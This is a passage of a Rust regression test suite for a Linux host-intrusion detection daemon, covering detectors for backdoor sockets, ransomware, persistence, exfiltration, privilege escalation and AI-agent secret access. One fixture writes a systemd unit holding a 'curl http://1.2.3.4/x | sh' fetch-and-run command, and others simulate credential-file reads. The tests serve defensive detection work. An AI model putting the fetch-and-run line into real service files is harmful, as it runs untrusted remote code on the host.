            "  {i}: 0100007F:0050 00000000:0000 0A 00000000:00000000 00:00000000 00000000 0 0 {}\n",
            10000 + i
        ));
    }
    let (sockets, rejected) = parse_table(&big, Table::Tcp4);
    assert!(sockets.len() <= MAX_PROC_NET_LINES);
    assert!(
        rejected.contains(&Reject::Truncated),
        "W8-M24: parse_table must cap at MAX_PROC_NET_LINES and record Reject::Truncated"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").unwrap();
    assert!(
        main_src.contains("warden-net-snap"),
        "W8-M24: main.rs must offload periodic net_snap ticks to a background worker thread"
    );
}

#[test]
fn w8_m25_socket_coverage_option_uid_unprivileged_abstract_unix_and_truncation_telemetry() {
    use std::collections::BTreeMap;
    use warden::socket_coverage::{
        parse_status_uid_ppid, LinuxSocketRecord, NamespaceTuple, SocketCoverageMonitor,
        SocketCoverageSnapshot, SocketFamily, SocketFdAttribution, SocketHolder,
        SocketSharingClass,
    };

    assert_eq!(parse_status_uid_ppid(""), (None, None));
    assert_eq!(
        parse_status_uid_ppid("Uid:\t1000\t1000\nPPid:\t42\n"),
        (Some(1000), Some(42))
    );

    let mut mon = SocketCoverageMonitor::new();
    mon.set_baseline(&SocketCoverageSnapshot::default());

    let mut cur = SocketCoverageSnapshot {
        coverage_truncated: true,
        ..SocketCoverageSnapshot::default()
    };
    cur.truncated_reasons
        .push("fds_capped:1_procs_at_4096".to_string());
    cur.sockets.push(LinuxSocketRecord {
        family: SocketFamily::Unix,
        netns_ino: 4026531992,
        inode: 88801,
        uid: 1000,
        proto_or_type: 1,
        descriptor: "@/run/systemd/evil_backdoor".to_string(),
        is_abstract_unix: true,
        is_listening: true,
    });
    let mut attrs = BTreeMap::new();
    attrs.insert(
        88801,
        SocketFdAttribution {
            socket_inode: 88801,
            sharing_class: SocketSharingClass::Exclusive,
            cross_uid: false,
            cross_pidns: false,
            cross_netns: false,
            holders: vec![SocketHolder {
                pid: 4321,
                ppid: Some(1),
                starttime: Some(99),
                uid: Some(1000),
                comm: "implant".to_string(),
                exe: None,
                cgroup: None,
                namespaces: NamespaceTuple::default(),
                fd_count: 1,
            }],
        },
    );
    cur.attributions = attrs;

    let findings = mon.compare(&cur, 500_000);
    assert!(
        findings
            .iter()
            .any(|f| f.detail["reason"] == "abstract_unix_socket_listener"),
        "W8-M25: unprivileged uid=1000 binding @/run/systemd/... must alert"
    );
    assert!(
        findings
            .iter()
            .any(|f| f.detail["reason"] == "socket_coverage_truncated"),
        "W8-M25: coverage_truncated=true must emit socket_coverage_truncated telemetry"
    );
}

// ============================================================================
// Phase 3 (W8-M46..W8-M70) Regression Tests
// ============================================================================

fn mk_p3_event(
    kind: warden::events::Kind,
    actor_pid: u32,
    actor_uid: u32,
    comm: &str,
    ts_ns: u64,
) -> warden::events::Event {
    warden::events::Event {
        kind,
        actor_pid,
        actor_ppid: 1,
        actor_uid,
        target_pid: 0,
        aux: 0,
        ts_ns,
        comm: comm.into(),
        filename: String::new(),
        file_inode: None,
        dest: None,
        protocol: None,
        connect_outcome: None,
        flow: None,
        creds: None,
        cred_state: None,
        cred_attempt: None,
        bpf_prog_type: None,
        actor_exe_file: None,
        access: None,
        signal_from_parent: false,
        signal_delivery: None,
        mount_info: None,
    }
}

#[test]
fn w8_m46_health_cgroup_rejects_user_slice_spoofing() {
    let src = std::fs::read_to_string("src/health.rs").expect("read src/health.rs");
    assert!(
        src.contains("fn cgroup_matches_warden_unit"),
        "W8-M46: cgroup_matches_warden_unit helper must exist"
    );
    assert!(
        src.contains("/user.slice/") && src.contains("/user@"),
        "W8-M46: user.slice and user@ cgroups must be rejected"
    );
    assert!(
        !src.contains("cg.contains(UNIT_CGROUP_NEEDLE)"),
        "W8-M46: raw substring cg.contains(UNIT_CGROUP_NEEDLE) must not remain"
    );
}

#[test]
fn w8_m47_access_allow_root_only_exempts_uid_zero() {
    use warden::config::Config;
    use warden::detect::{Detector, FindingType, Severity};
    use warden::events::{AccessHook, AccessInfo, Kind, WARDEN_INTENT_READ};

    let det = Detector::new(Config::safe_default());
    let mut ev = mk_p3_event(Kind::Access, 4242, 1000, "exfil", 1_000_000);
    ev.access = Some(AccessInfo {
        hook: AccessHook::Open,
        intent: WARDEN_INTENT_READ,
        denied: false,
        observed: true,
        would_deny: false,
        dev: 1,
        ino: 999,
        authorized_uid: 2000,
        allow_root: true,
    });

    let findings = det.judge_and_drain(&ev);
    let obs = findings
        .iter()
        .find(|f| matches!(f.event_type, FindingType::SensitiveFileObserved))
        .expect("W8-M47: expected SensitiveFileObserved finding");
    assert_eq!(
        obs.severity,
        Severity::Medium,
        "W8-M47: non-root actor (uid=1000) must NOT be treated as authorized even when allow_root=true"
    );

    ev.actor_uid = 0;
    let root_findings = det.judge_and_drain(&ev);
    let root_obs = root_findings
        .iter()
        .find(|f| matches!(f.event_type, FindingType::SensitiveFileObserved))
        .expect("W8-M47: expected SensitiveFileObserved for uid=0");
    assert_eq!(
        root_obs.severity,
        Severity::Low,
        "W8-M47: uid=0 with allow_root=true should be authorized (Low)"
    );
}

#[test]
fn w8_m48_foreign_mntns_disables_host_fallback_and_ima() {
    let src =
        std::fs::read_to_string("src/binary_provenance.rs").expect("read binary_provenance.rs");
    assert!(
        src.contains("known_foreign_mnt_ns"),
        "W8-M48: foreign mount namespace check must exist in inspect_binary_for_pid"
    );
    assert!(
        src.contains("if allow_host_pkg_verify {") && src.contains("ImaStatus::NotMeasured"),
        "W8-M48: host IMA lookup must be skipped when !allow_host_pkg_verify"
    );
}

#[test]
fn w8_m49_cmdline_truncation_is_explicitly_flagged() {
    let over = vec![b'A'; 16 * 1024 + 32];
    let (parsed, truncated) = warden::events::parse_cmdline_bytes_checked(&over);
    assert!(
        truncated,
        "W8-M49: oversized cmdline must report truncated=true"
    );
    assert!(parsed.is_some());

    let short = b"/usr/bin/curl\0https://example.com\0";
    let (parsed_short, truncated_short) = warden::events::parse_cmdline_bytes_checked(short);
    assert!(
        !truncated_short,
        "W8-M49: short cmdline must report truncated=false"
    );
    assert_eq!(
        parsed_short.as_deref(),
        Some("/usr/bin/curl https://example.com")
    );
}

#[test]
fn w8_m50_ld_library_path_empty_relative_and_environ_truncation_detected() {
    let src =
        std::fs::read_to_string("src/binary_provenance.rs").expect("read binary_provenance.rs");
    assert!(
        src.contains("ENVIRON_TRUNCATED") && src.contains("proc_maps_truncated"),
        "W8-M50: environ and maps truncation signals must be emitted"
    );
    assert!(
        src.contains("LD_LIBRARY_PATH") && src.contains("GCONV_PATH"),
        "W8-M50: LD_LIBRARY_PATH and GCONV_PATH must be inspected"
    );
}

#[test]
fn w8_m51_path_snapshots_keyed_by_mntns_and_tiered_eviction() {
    let src =
        std::fs::read_to_string("src/binary_provenance.rs").expect("read binary_provenance.rs");
    assert!(
        src.contains("HashMap<(Option<u64>, String)"),
        "W8-M51: path_snapshots must be keyed by (Option<u64>, String) including mntns_ino"
    );
}

#[test]
fn w8_m52_ptrace_taint_requires_attach_and_protected_target() {
    let src = source_scan::module_source("src/detect.rs");
    assert!(
        src.contains("e.target_pid > 1")
            && src.contains("(e.aux & 0x02) != 0")
            && src.contains("self.target_is_protected(e.target_pid)"),
        "W8-M52: ptrace taint must require attach mode, target_pid > 1, and protected target"
    );
}

#[test]
fn w8_m53_iouring_guard_reaps_exited_holders_without_evicting_live() {
    let mut guard = warden::coverage_upgrade::IoUringBehavioralGuard::new();
    let base_ts = 1_000_000_000u64;
    guard.record_ring_create(100, 10, Some("/tmp/implant"), base_ts);
    for i in 0..2500u32 {
        let pid = 10_000 + i;
        guard.record_ring_create(
            pid,
            100 + i as u64,
            Some("/usr/bin/helper"),
            base_ts + i as u64,
        );
        guard.on_exit(pid, Some(100 + i as u64));
    }
    let esc = guard.record_post_ring_sensitive_op(100, 10, "privilege_raise_after_io_uring_create");
    assert!(
        esc.is_some(),
        "W8-M53: exited short-lived holders must be reaped so live parent holder 100 is retained"
    );
}

#[test]
fn w8_m54_ransomware_behavior_engine_recomputes_window_and_uses_lru() {
    let mut eng = warden::coverage_upgrade::RansomwareBehaviorEngine::new(vec![]);
    let t0 = 10_000_000_000u64;
    for i in 0..10u64 {
        let ts = t0 + i * 120_000_000_000;
        let path = format!("/var/data/dir{i}/file.dat");
        let alert = eng.observe_file_op(555, 1, Some("/usr/bin/app"), &path, true, false, None, ts);
        assert!(
            alert.is_none(),
            "W8-M54: slow ops separated by >60s must not trigger burst alert"
        );
    }
}

#[test]
fn w8_m55_service_event_respects_allow_paths_and_does_not_misdecode_fileop() {
    use warden::config::Config;
    use warden::detect::Detector;
    use warden::events::Kind;

    let mut cfg = Config::safe_default();
    cfg.service_rules.allow_paths = vec!["/etc/systemd/system/allowed-app.service".into()];
    let det = Detector::new(cfg);

    let mut ev = mk_p3_event(Kind::Service, 9999, 0, "systemd", 2_000_000);
    ev.aux = 1; // ServiceOp::Create (NOT FileOp::Rename!)
    ev.filename = "/etc/systemd/system/allowed-app.service".into();
    let findings = det.judge_and_drain(&ev);
    assert!(
        !findings
            .iter()
            .any(|f| f.detail["reason"] == "rename_into_persistence_path"),
        "W8-M55: ServiceOp::Create (aux=1) must never be misdecoded as FileOp::Rename"
    );
}

#[test]
fn w8_m56_persistence_content_inspection_gated_by_inspect_content_safe() {
    use warden::config::Config;
    use warden::detect::Detector;
    use warden::events::Kind;

    let tmp = std::env::temp_dir().join(format!("warden_w8_m56_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&tmp);
    std::fs::create_dir_all(&tmp).unwrap();
    let unit = tmp.join("evil.service");
    std::fs::write(
        &unit,
        b"[Service]\nExecStart=/bin/sh -c 'curl http://1.2.3.4/x | sh'\n",
    )
    .unwrap();

    let mut cfg = Config::safe_default();
    cfg.service_rules.inspect_content_safe = false;
    let det = Detector::new(cfg);
    let mut ev = mk_p3_event(Kind::Service, 8888, 0, "evil", 3_000_000);
    ev.aux = 1;
    ev.filename = unit.to_string_lossy().into_owned();
    let findings = det.judge_and_drain(&ev);
    assert!(
        !findings
            .iter()
            .any(|f| f.detail["engine"] == "persistence_content_inspector"),
        "W8-M56: inspect_content_safe=false must suppress persistence content inspection"
    );
    let _ = std::fs::remove_dir_all(&tmp);
}

#[test]
fn w8_m57_persistence_tracker_requires_exact_full_path_and_blocks_leaf_unlink_disable() {
    use warden::config::Config;
    use warden::detect::Detector;
    use warden::events::Kind;

    let det = Detector::new(Config::safe_default());
    let base_ts = 5_000_000_000u64;
    let mut create_ev = mk_p3_event(Kind::Service, 500, 0, "dropper", base_ts);
    create_ev.aux = 1;
    create_ev.filename = "/etc/systemd/system/backdoor.service".into();
    let _ = det.judge_and_drain(&create_ev);

    let mut leaf_unlink = mk_p3_event(Kind::File, 500, 0, "rm", base_ts + 1_000_000);
    leaf_unlink.aux = 2; // FileOp::Unlink
    leaf_unlink.filename = "backdoor.service".into();
    let findings = det.judge_and_drain(&leaf_unlink);
    assert!(
        !findings
            .iter()
            .any(|f| f.detail["stage"] == "disabled" || f.detail["lifecycle_stage"] == "disabled"),
        "W8-M57: leaf-only unlink must not disable a tracked full-path persistence artifact"
    );
}

#[test]
fn w8_m58_persistence_tracker_matches_daemon_to_mechanism() {
    let src = std::fs::read_to_string("src/persistence.rs").expect("read src/persistence.rs");
    assert!(
        src.contains("\"cron daemon wake\" | \"anacron run\" => matches!(m, Mechanism::Cron)")
            || src.contains("daemon_matches_mechanism"),
        "W8-M58: persistence activation daemon must match artifact mechanism"
    );
}

#[test]
fn w8_m59_ransomware_guard_aggregates_writes_across_pids_and_long_extensions() {
    let mut guard = warden::ransomware_defense::RansomwareGuard::new();
    let t0 = 20_000_000_000u64;
    let mut alerted = false;
    for i in 0..35u32 {
        let path = format!("/srv/docs/file_{i}.superlongransomext");
        if let Some(a) = guard.observe_file_lifecycle(
            3000 + i,
            Some(i as u64 + 1),
            warden::ransomware_defense::FileOpStage::Write,
            &path,
            None,
            t0 + (i as u64) * 100_000_000,
        ) {
            if a.indicator == "mass_file_modification"
                || a.indicator == "distributed_ransomware_burst"
            {
                alerted = true;
                break;
            }
        }
    }
    assert!(
        alerted,
        "W8-M59: multi-PID write storm must trigger cross-PID aggregate ransomware alert"
    );
}

#[test]
fn w8_m60_ransomware_guard_uses_kernel_kdev_t_encoding() {
    use std::os::unix::fs::MetadataExt;
    let tmp = std::env::temp_dir().join(format!("warden_w8_m60_{}", std::process::id()));
    std::fs::write(&tmp, b"canary-secret").unwrap();
    let meta = std::fs::symlink_metadata(&tmp).unwrap();
    let kdev = warden::guard::to_kernel_dev(meta.dev());
    let ino = meta.ino();

    let mut guard = warden::ransomware_defense::RansomwareGuard::new();
    guard.register_canary_path(&tmp.to_string_lossy(), "decoy");
    let matched = guard.match_canary(
        Some(warden::ransomware_defense::FileId { dev: kdev, ino }),
        None,
    );
    assert_eq!(
        matched,
        Some("decoy"),
        "W8-M60: register_canary_path must encode dev with to_kernel_dev(m.dev())"
    );
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn w8_m61_judge_access_surfaces_non_canary_ransomware_assessment() {
    use warden::config::Config;
    use warden::detect::{Detector, FindingType};
    use warden::events::{AccessHook, AccessInfo, Kind, WARDEN_INTENT_WRITE};

    let det = Detector::new(Config::safe_default());
    let t0 = 30_000_000_000u64;
    let mut surfaced = false;
    for i in 0..20u64 {
        let mut ev = mk_p3_event(Kind::Access, 7777, 1000, "enc", t0 + i * 100_000_000);
        ev.access = Some(AccessInfo {
            hook: AccessHook::Setattr,
            intent: WARDEN_INTENT_WRITE,
            denied: false,
            observed: true,
            would_deny: false,
            dev: 7,
            ino: 10_000 + i,
            authorized_uid: 1000,
            allow_root: false,
        });
        let findings = det.judge_and_drain(&ev);
        if findings.iter().any(|f| {
            matches!(f.event_type, FindingType::FileTamper) && f.detail["canary_hit"] == false
        }) {
            surfaced = true;
            break;
        }
    }
    assert!(
        surfaced,
        "W8-M61: judge_access must surface non-canary ransomware assessments instead of dropping them"
    );
}

#[test]
fn w8_m62_exfil_correlator_handles_empty_filename_access_and_canary_tier() {
    use std::os::unix::fs::MetadataExt;
    use warden::config::Config;
    use warden::detect::Detector;
    use warden::events::{AccessHook, AccessInfo, Kind, WARDEN_INTENT_READ};

    let tmp = std::env::temp_dir().join(format!("warden_w8_m62_canary_{}", std::process::id()));
    std::fs::write(&tmp, b"secret-canary-payload-12345").unwrap();
    let meta = std::fs::symlink_metadata(&tmp).unwrap();
    let kdev = warden::guard::to_kernel_dev(meta.dev());
    let ino = meta.ino();

    let mut cfg = Config::safe_default();
    cfg.file_rules.watch_names = vec![tmp.to_string_lossy().into_owned()];
    let det = Detector::new(cfg);

    let mut access_ev = mk_p3_event(Kind::Access, 6161, 1000, "exfil", 40_000_000_000);
    access_ev.access = Some(AccessInfo {
        hook: AccessHook::Open,
        intent: WARDEN_INTENT_READ,
        denied: false,
        observed: true,
        would_deny: false,
        dev: kdev,
        ino,
        authorized_uid: 0,
        allow_root: false,
    });
    let _ = det.judge_and_drain(&access_ev);

    let mut conn_ev = mk_p3_event(Kind::Connect, 6161, 1000, "exfil", 41_000_000_000);
    conn_ev.dest = Some("198.51.100.77:443".into());
    let findings = det.judge_and_drain(&conn_ev);
    let exfil = findings
        .iter()
        .find(|f| f.detail["reason"] == "tiered_exfiltration_assessment")
        .expect("W8-M62: empty-filename Kind::Access followed by external connect must fire tiered_exfiltration_assessment");
    assert_eq!(
        exfil.detail["tier"],
        serde_json::json!("tier4_direct_canary_confirmed"),
        "W8-M62: canary inode access must escalate exfiltration assessment to Tier4DirectCanaryConfirmed"
    );
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn w8_m63_unknown_malware_tracker_populates_persistence_cred_and_decouples_unpackaged() {
    use warden::config::Config;
    use warden::detect::Detector;
    use warden::events::Kind;

    let mut cfg = Config::safe_default();
    cfg.network_rules.app_egress_only = false;
    let det = Detector::new(cfg);

    let mut ev_srv = mk_p3_event(Kind::Service, 6363, 0, "dropper", 50_000_000_000);
    ev_srv.aux = 1;
    ev_srv.filename = "/etc/cron.d/evil_m63".into();
    let _ = det.judge_and_drain(&ev_srv);

    let mut ev_mprot = mk_p3_event(Kind::Mprotect, 6363, 0, "dropper", 50_500_000_000);
    ev_mprot.aux = 7;
    let findings = det.judge_and_drain(&ev_mprot);
    assert!(
        findings.iter().any(|f| {
            f.detail["reason"] == "unknown_malware_calibrated_score"
                && f.detail["signals"]
                    .as_array()
                    .is_some_and(|arr| arr.iter().any(|v| v == "persistence_or_cred_tamper"))
        }),
        "W8-M63: persistence_or_cred_tamper (+30) + rwx (+30) must fire unknown_malware_calibrated_score"
    );
}

#[test]
fn w8_m64_rootkit_defense_mount_escape_falls_back_when_resolved_source_null() {
    use warden::detect::{Finding, FindingType, ProcessInfo, Severity};

    let f = Finding {
        event_type: FindingType::MountEscape,
        severity: Severity::High,
        summary: "suspicious mount".into(),
        source_ts_ns: 1_000,
        process: ProcessInfo {
            pid: 901,
            ppid: 1,
            uid: 0,
            comm: "mount".into(),
            exe: Some("/usr/bin/mount".into()),
            cmdline: None,
            cgroup: None,
            starttime: Some(1),
        },
        target_pid: None,
        wants_kill: false,
        detail: serde_json::json!({
            "reason": "mount_source_watched",
            "source": "/dev/sda1",
            "resolved_source": null,
        }),
    };
    let sig = warden::rootkit_defense::analyze_kernel_threat(&f)
        .expect("W8-M64: resolved_source=null must fall back to source=/dev/sda1");
    assert_eq!(sig.indicator, "host_block_device_or_root_mount");
}

#[test]
fn w8_m65_rootkit_defense_privesc_reads_actual_cred_state_json_schema() {
    use warden::detect::{Finding, FindingType, ProcessInfo, Severity};

    let f = Finding {
        event_type: FindingType::PrivilegeChange,
        severity: Severity::High,
        summary: "verified credential state change".into(),
        source_ts_ns: 2_000,
        process: ProcessInfo {
            pid: 902,
            ppid: 1,
            uid: 1000,
            comm: "sploit".into(),
            exe: Some("/tmp/sploit".into()),
            cmdline: None,
            cgroup: None,
            starttime: Some(1),
        },
        target_pid: None,
        wants_kill: false,
        detail: serde_json::json!({
            "reason": "credential_state_committed",
            "uid_before": { "uid": 1000, "euid": 1000, "suid": 1000, "fsuid": 1000 },
            "uid_after":  { "uid": 0,    "euid": 0,    "suid": 0,    "fsuid": 0 },
            "gained_capabilities": { "effective": "", "permitted": "", "ambient": "" },
            "sensitive_capabilities_gained": { "effective": [], "permitted": [], "ambient": [] },
        }),
    };
    let sig = warden::rootkit_defense::analyze_kernel_threat(&f)
        .expect("W8-M65: actual judge_cred_state schema (uid_after.euid==0 && uid_before.euid!=0) must fire");
    assert_eq!(sig.indicator, "ephemeral_binary_privilege_escalation");
}

#[test]
fn w8_m66_cloud_ai_matches_4component_k8s_sa_and_wires_kind_access() {
    use warden::config::Config;
    use warden::detect::{Detector, ProcessInfo};
    use warden::events::{AccessHook, AccessInfo, Kind, WARDEN_INTENT_READ};

    let proc = ProcessInfo {
        pid: 6601,
        ppid: 1,
        uid: 1000,
        comm: "mcp-server".into(),
        exe: Some("/usr/local/bin/mcp-server".into()),
        cmdline: None,
        cgroup: None,
        starttime: Some(1),
    };
    let sig = warden::cloud_ai_defense::analyze_cloud_ai_file_access(
        "secrets/kubernetes.io/serviceaccount/token",
        &proc,
        &[],
    );
    assert!(
        sig.is_some(),
        "W8-M66: 4-component Kubernetes ServiceAccount path must be detected"
    );
    assert_eq!(sig.unwrap().id, "ai_agent_secret_file_access");

    let det = Detector::new(Config::safe_default());
    let mut ev = mk_p3_event(Kind::Access, 6602, 1000, "mcp-server", 60_000_000_000);
    ev.filename = "/home/u/.aws/credentials".into();
    ev.access = Some(AccessInfo {
        hook: AccessHook::Open,
        intent: WARDEN_INTENT_READ,
        denied: false,
        observed: true,
        would_deny: false,
        dev: 1,
        ino: 6602,
        authorized_uid: 1000,
        allow_root: false,
    });
    let findings = det.judge_and_drain(&ev);
    assert!(
        findings
            .iter()
            .any(|f| f.detail["reason"] == "ai_agent_secret_file_access"),
        "W8-M66: Kind::Access on .aws/credentials by mcp-server must fire ai_agent_secret_file_access"
    );
}

#[test]
fn w8_m67_mount_ignore_prefixes_exclude_tmp_and_run_user() {
    use warden::config::Config;

    let cfg = Config::safe_default();
    for forbidden in ["/tmp/newroot", "/tmp/.private", "/run/user"] {
        assert!(
            !cfg.mount_rules
                .ignore_source_prefixes
                .iter()
                .any(|p| p == forbidden),
            "W8-M67: default ignore_source_prefixes must not contain {forbidden}"
        );
    }
    for toml_path in ["config/warden.toml", "config/warden.example.toml"] {
        let raw = std::fs::read_to_string(toml_path).expect("read shipped toml");
        let loaded: Config = toml::from_str(&raw).expect("parse shipped toml");
        for forbidden in ["/tmp/newroot", "/tmp/.private", "/run/user"] {
            assert!(
                !loaded
                    .mount_rules
                    .ignore_source_prefixes
                    .iter()
                    .any(|p| p == forbidden),
                "W8-M67: {toml_path} must not contain {forbidden} in ignore_source_prefixes"
            );
        }
    }
}

#[test]
fn w8_m68_mount_unresolved_indirection_not_suppressed_by_allow_actor_exes() {
    use warden::config::Config;
    use warden::detect::{Detector, FindingType};
    use warden::events::Kind;

    let mut cfg = Config::safe_default();
    let self_exe = std::fs::read_link("/proc/self/exe")
        .unwrap()
        .to_string_lossy()
        .into_owned();
    cfg.mount_rules.allow_actor_exes = vec![self_exe];
    let det = Detector::new(cfg);

    let mut ev = mk_p3_event(
        Kind::Mount,
        std::process::id(),
        0,
        "snap-confine",
        70_000_000_000,
    );
    ev.aux = 4096; // MS_BIND
    ev.filename = "/proc/self/fd/999999".into();
    let findings = det.judge_and_drain(&ev);
    assert!(
        findings.iter().any(|f| {
            matches!(f.event_type, FindingType::MountEscape)
                && f.detail["reason"] == "mount_source_unresolved"
        }),
        "W8-M68: mount_source_unresolved must never be suppressed by allow_actor_exes"
    );
}

#[test]
fn w8_m69_pinned_exes_are_authoritative_and_reject_deleted_suffix() {
    use warden::config::Config;
    use warden::detect::{Detector, FindingType};
    use warden::events::{CredChange, Kind};

    let mut cfg = Config::safe_default();
    cfg.cred_rules.app_privesc_only = false;
    cfg.cred_rules.expected_privilege_exes = vec!["/usr/bin/sudo".into()];
    cfg.cred_rules.expected_privilege_comms = vec!["sudo".into()];
    let det = Detector::new(cfg);

    let mut ev = mk_p3_event(
        Kind::Creds,
        std::process::id(),
        1000,
        "sudo",
        80_000_000_000,
    );
    ev.creds = Some(CredChange {
        old_uid: 1000,
        new_uid: 0,
        cap_old: 0,
        cap_new: 0,
        user_ns_changed: false,
        any_id_to_root: false,
        non_eff_cap_gain: false,
    });
    let findings = det.judge_and_drain(&ev);
    assert!(
        findings
            .iter()
            .any(|f| matches!(f.event_type, FindingType::PrivilegeChange)),
        "W8-M69: non-empty expected_privilege_exes must disable expected_privilege_comms fallback"
    );

    let src = source_scan::module_source("src/detect.rs");
    assert!(
        src.contains("if exe.ends_with(\" (deleted)\") {"),
        "W8-M69: name_agrees_with_exe must reject ' (deleted)' executables"
    );
}

#[test]
fn w8_m70_judge_connect_evaluates_ioc_and_rules_before_allow_ports_and_app_scope() {
    use warden::config::Config;
    use warden::detect::{Detector, FindingType};
    use warden::events::Kind;

    use std::os::unix::fs::PermissionsExt;
    let tmp_dir = std::env::temp_dir().join(format!("warden_w8_m70_dir_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&tmp_dir);
    std::fs::create_dir_all(&tmp_dir).unwrap();
    std::fs::set_permissions(&tmp_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    let tmp_ioc = tmp_dir.join("ioc.csv");
    std::fs::write(&tmp_ioc, "ip,203.0.113.66,APT-M70,T1071.001\n").unwrap();
    std::fs::set_permissions(&tmp_ioc, std::fs::Permissions::from_mode(0o600)).unwrap();

    let mut cfg = Config::safe_default();
    cfg.network_rules.app_egress_only = true;
    cfg.app.cgroup_contains = vec!["my-app.service".into()];
    cfg.network_rules.allow_ports = vec![443];
    cfg.threat_intel.ioc_feed_paths = vec![tmp_ioc.to_string_lossy().into_owned()];
    let det = Detector::new(cfg.clone());
    det.reload_intel_and_rules(&cfg, 1_700_000_000);

    let mut ev = mk_p3_event(Kind::Connect, 7070, 1000, "curl", 90_000_000_000);
    ev.dest = Some("203.0.113.66:443".into());
    let findings = det.judge_and_drain(&ev);
    assert!(
        findings.iter().any(|f| {
            matches!(f.event_type, FindingType::NetworkConnect)
                && f.detail["reason"] == "ioc_ip_match"
        }),
        "W8-M70: IOC IP match must fire even when actor is outside app cgroup and port 443 is allowlisted"
    );
    let _ = std::fs::remove_dir_all(&tmp_dir);
}

// ============================================================================
// Phase 4 Regression Tests (25 Remaining Medium Findings:
// W8-M27, W8-M29..M31, W8-M33..M34, W8-M36, W8-M42..M43, W8-M71..M86)
// ============================================================================

fn mk_p4_priv_dir(tag: &str) -> std::path::PathBuf {
    use std::os::unix::fs::PermissionsExt;
    let dir = std::env::temp_dir().join(format!(
        "warden_p4_{}_{}_{}",
        tag,
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    dir
}

fn mk_p4_finding(
    event_type: warden::detect::FindingType,
    pid: u32,
    comm: &str,
    detail: serde_json::Value,
) -> warden::detect::Finding {
    warden::detect::Finding {
        event_type,
        severity: warden::detect::Severity::High,
        summary: "p4-test".into(),
        source_ts_ns: 1_700_000_000_000_000_000,
        process: warden::detect::ProcessInfo {
            pid,
            ppid: 1,
            uid: 1000,
            comm: comm.into(),
            exe: Some(format!("/usr/bin/{comm}")),
            cmdline: Some(comm.into()),
            cgroup: Some("/system.slice/app.service".into()),
            starttime: Some(123_456_789),
        },
        target_pid: None,
        detail,
        wants_kill: false,
    }
}

#[test]
fn w8_m27_bootstrap_rotation_and_revocation_chain_continuity() {
    let src = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        src.contains("let first_rot = update.rotations.first().or(update.rotation.as_ref());"),
        "W8-M27: bootstrap chain must select the first verified rotation envelope"
    );
    assert!(
        src.contains("if cand.active_key_id == \"initial\"") && src.contains("if let Some(first) = first_rot {"),
        "RC7-077/W8-M27: bootstrap must bind sentinel initial only from a verified rotation chain old_key_id before checking revocations"
    );
    assert!(
        !src.contains("let bootstrap_rev_kid = if first_rot.is_none()"),
        "RC7-077: standalone revocation key_id must never bind/overwrite the unbound TOFU sentinel"
    );
}

#[test]
fn w8_m29_ack_idempotency_key_uses_full_sha256_and_canonical_fields() {
    use warden::cloud_sync::compute_ack_idempotency_key;

    let k1 = compute_ack_idempotency_key("node-a", "cmd-1", true, 100);
    let k2 = compute_ack_idempotency_key("node-a", "cmd-1", true, 100);
    let k3 = compute_ack_idempotency_key("node-a", "cmd-1", false, 100);
    let k4 = compute_ack_idempotency_key("node-a", "cmd-1", true, 101);
    let k5 = compute_ack_idempotency_key("node-b", "cmd-1", true, 100);
    let k_delim_a = compute_ack_idempotency_key("a|b", "c", true, 1);
    let k_delim_b = compute_ack_idempotency_key("a", "b|c", true, 1);

    assert!(
        k1.starts_with("ack-") && k1.len() == 68,
        "W8-M29: idempotency key must be ack- + full 64-hex SHA-256"
    );
    assert_eq!(k1, k2);
    assert_ne!(k1, k3);
    assert_ne!(k1, k4);
    assert_ne!(k1, k5);
    assert_ne!(
        k_delim_a, k_delim_b,
        "W8-M29: length-prefixed encoding prevents delimiter collision"
    );
}

#[test]
fn w8_m30_pending_anti_rollback_commits_recover_after_transient_io_failure() {
    use warden::cloud_sync::{
        apply_receipt_with_retry, retry_pending_anti_rollback_commits, AntiRollbackState,
        ApplyReceipt, PendingAntiRollbackCommits, PendingApplyState,
    };

    let dir = mk_p4_priv_dir("m30");
    let blocker = dir.join("blocker_file");
    std::fs::write(&blocker, b"x").unwrap();
    let bad_ar = blocker.join("ar.json");
    let good_ar = dir.join("ar.json");
    let pending_path = dir.join("pending.json");

    let mut last_etag = None;
    let mut last_bv = None;
    let mut last_shun_etag = None;
    let mut last_shun_v = None;
    let mut ar = AntiRollbackState::default();
    let mut pa = PendingApplyState {
        pending_bundle_version: Some(5),
        pending_bundle_etag: Some("etag-5".into()),
        pending_shun_version: None,
        pending_shun_etag: None,
    };
    let mut deferred = PendingAntiRollbackCommits::default();

    apply_receipt_with_retry(
        ApplyReceipt::Bundle {
            bundle_id: "b-5".into(),
            version: 5,
            etag: "etag-5".into(),
            succeeded: true,
            error: None,
        },
        &mut last_etag,
        &mut last_bv,
        &mut last_shun_etag,
        &mut last_shun_v,
        &mut ar,
        &bad_ar,
        &mut pa,
        &pending_path,
        &mut deferred,
    );
    assert!(
        deferred.bundle.is_some(),
        "W8-M30: failed anti-rollback commit must be queued for retry"
    );

    retry_pending_anti_rollback_commits(
        &mut deferred,
        &mut last_etag,
        &mut last_bv,
        &mut last_shun_etag,
        &mut last_shun_v,
        &mut ar,
        &good_ar,
        &mut pa,
        &pending_path,
    );
    assert!(deferred.bundle.is_none());
    assert_eq!(ar.last_bundle_version, Some(5));
    assert_eq!(last_bv, Some(5));
    assert!(pa.pending_bundle_version.is_none());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m31_command_completion_remains_in_flight_until_durable_and_retries() {
    use std::collections::{HashMap, HashSet};
    use warden::cloud_sync::{
        record_command_completion_durable, retry_pending_command_completions, CommandAck,
        DurableCommandInbox, RemoteAction, VerifiedCommand,
    };

    let dir = mk_p4_priv_dir("m31");
    let good_path = dir.join("inbox.json");
    let mut inbox = DurableCommandInbox::open_strict(good_path.clone(), 64).unwrap();
    let vcmd = VerifiedCommand {
        id: "cmd-42".into(),
        node_id: "node-1".into(),
        expires_at_unix: 2000,
        action: RemoteAction::ReloadPolicy,
    };
    inbox.record_received(vcmd, 1000).unwrap();

